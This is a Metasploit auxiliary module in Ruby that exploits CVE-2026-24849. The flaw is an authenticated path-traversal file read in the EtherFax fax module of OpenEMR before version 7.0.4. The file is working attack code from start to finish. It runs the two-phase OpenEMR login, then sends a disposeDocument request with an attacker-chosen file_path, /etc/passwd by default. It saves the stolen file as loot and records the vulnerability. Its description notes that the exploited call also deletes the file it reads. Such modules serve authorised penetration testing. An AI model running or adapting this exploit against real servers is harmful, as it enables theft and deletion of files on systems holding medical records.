##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Authenticated Arbitrary File Read (EtherFax disposeDocument)',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the Fax/SMS
          (EtherFax) module of OpenEMR prior to 7.0.4 (CVE-2026-24849).
          EtherFaxActions::disposeDoc() takes the caller-supplied 'file_path' request
          parameter, checks file_exists(), and passes it straight to readfile() with no
          path canonicalization, allow-listing, or authorization check beyond holding a
          valid session. Any authenticated user can read arbitrary server-side files as
          the web-server user. Requires the Fax/SMS module enabled with EtherFax (or
          RingCentral) as the configured provider so AppDispatch instantiates a fax
          controller. Note: disposeDoc() unlinks the file after reading, so target
          root-owned files whose parent directory is not web-writable.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849'],
          ['CWE', '22']
        ],
        'DisclosureDate' => 'Jan 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(443),
        OptBool.new('SSL', [true, 'Use SSL', true]),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'OpenEMR password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('TARGETFILE', [true, 'Absolute path of the server-side file to read', '/etc/passwd'])
      ]
    )
  end

  def base_uri
    normalize_uri(target_uri.path.to_s)
  end

  # Seed a PHP session, perform the OpenEMR two-phase login, and return the
  # authenticated cookie jar. Returns nil on failure.
  def authenticate
    site = datastore['SITE']

    print_status('Seeding PHP session via login_screen.php...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(base_uri, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response seeding the session')
      return nil
    end

    cookies = res.get_cookies

    print_status("Authenticating as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(base_uri, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'].to_s,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP #{res.code} from the login request")
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/ || location =~ /error=1/ ||
       body.include?('login_screen.php') || body.include?('error=1')
      print_error('Authentication failed (bad credentials or site)')
      return nil
    end

    # Refresh cookies -- the session id rotates on successful login.
    refreshed = res.get_cookies
    cookies = refreshed unless refreshed.nil? || refreshed.empty?

    # Two-phase login (OpenEMR 7.0.3+): the login POST 302s to main.php?token_main=...
    # The session is NOT authenticated until that exact redirect URL is fetched.
    if location =~ /token_main/
      print_status('Finalizing session via token_main redirect...')
      finalize_uri = location

      # Build a request-usable URI (absolute or relative handled by send_request_cgi).
      if finalize_uri =~ %r{^https?://}i
        finalize_uri = finalize_uri.sub(%r{^https?://[^/]+}i, '')
      end

      res = send_request_cgi(
        'method' => 'GET',
        'uri' => finalize_uri,
        'cookie' => cookies
      )

      if res
        refreshed = res.get_cookies
        cookies = refreshed unless refreshed.nil? || refreshed.empty?
      end
    else
      print_warning('No token_main redirect observed; continuing (older OpenEMR build?)')
    end

    cookies
  end

  def run
    cookies = authenticate
    return unless cookies

    site = datastore['SITE']
    target_file = datastore['TARGETFILE']

    print_status("Requesting arbitrary file read of '#{target_file}'...")
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(
        base_uri,
        'interface', 'modules', 'custom_modules', 'oe-module-faxsms', 'index.php'
      ),
      'cookie' => cookies,
      'vars_get' => {
        'site' => site,
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => target_file,
        'action' => 'download'
      }
    )

    unless res
      print_error('No response from the fax module endpoint')
      return
    end

    body = res.body.to_s

    fail_markers = [
      'login_screen.php?error=1',
      'login_screen.php',
      'Problem with download',
      'Site ID is missing',
      'session timeout',
      'Session timed out'
    ]

    hit = fail_markers.find { |m| body.include?(m) }
    if hit
      print_error("Exploit failed: response contains failure marker (#{hit})")
      return
    end

    unless body.include?('root:x:0:0')
      print_error('Exploit did not return the expected file contents (not vulnerable, module disabled, or file unreadable)')
      return
    end

    print_good("Arbitrary file read succeeded for #{target_file}")
    print_line(body)

    path = store_loot(
      'openemr.file',
      'application/octet-stream',
      rhost,
      body,
      File.basename(target_file),
      "OpenEMR CVE-2026-24849 arbitrary file read: #{target_file}"
    )
    print_good("File contents stored in: #{path}")

    report_vuln(
      host: rhost,
      port: rport,
      name: 'OpenEMR Authenticated Arbitrary File Read (CVE-2026-24849)',
      refs: references,
      info: "Read #{target_file} via EtherFax disposeDocument file_path parameter"
    )
  end
end